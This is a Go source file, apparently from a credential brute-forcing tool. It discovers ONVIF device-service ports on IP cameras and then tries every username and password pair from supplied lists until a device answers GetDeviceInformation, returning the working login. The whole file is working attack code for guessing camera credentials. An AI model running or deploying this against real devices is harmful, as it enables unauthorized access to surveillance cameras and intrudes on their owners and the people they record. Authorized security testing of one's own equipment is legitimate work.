package brute

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"
)

func onvifProbe(ctx context.Context, host string, port int, body string, timeout time.Duration) (int, string) {
	url := fmt.Sprintf("http://%s:%d/onvif/device_service", host, port)
	req, err := http.NewRequestWithContext(ctx, "POST", url, strings.NewReader(body))
	if err != nil {
		return 0, ""
	}
	req.Header.Set("Content-Type", "application/soap+xml; charset=utf-8")
	client := &http.Client{Timeout: timeout}
	resp, err := client.Do(req)
	if err != nil {
		return 0, ""
	}
	defer resp.Body.Close()
	data, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	return resp.StatusCode, string(data)
}

func onvifDiscoverPorts(ctx context.Context, cfg Config) []int {
	unauthBody := fmt.Sprintf(onvifEnvelopeTmpl, "")
	var responsive []int
	for _, port := range cfg.ONVIFPorts {
		status, _ := onvifProbe(ctx, cfg.Host, port, unauthBody, cfg.Timeout)
		if status == 200 || status == 401 {
			responsive = append(responsive, port)
		}
	}
	return responsive
}

func onvifBrute(ctx context.Context, cfg Config) *Result {
	responsive := onvifDiscoverPorts(ctx, cfg)
	if len(responsive) == 0 {
		return nil
	}
	total := len(responsive) * len(cfg.Usernames) * len(cfg.Passwords)
	completed := 0

	for _, port := range responsive {
		for _, user := range cfg.Usernames {
			for _, pass := range cfg.Passwords {
				if ctx.Err() != nil {
					return nil
				}
				completed++
				if cfg.OnProgress != nil {
					cfg.OnProgress("onvif", completed, total,
						fmt.Sprintf("%s:%d %s:%s", cfg.Host, port, user, pass))
				}
				authBody := fmt.Sprintf(onvifEnvelopeTmpl, onvifBuildAuth(user, pass))
				status, respBody := onvifProbe(ctx, cfg.Host, port, authBody, cfg.Timeout)
				if status == 200 && strings.Contains(respBody, "GetDeviceInformationResponse") {
					return &Result{
						Protocol: "onvif",
						Host:     cfg.Host,
						Port:     port,
						Username: user,
						Password: pass,
					}
				}
				if cfg.Delay > 0 {
					time.Sleep(cfg.Delay)
				}
			}
		}
	}
	return nil
}
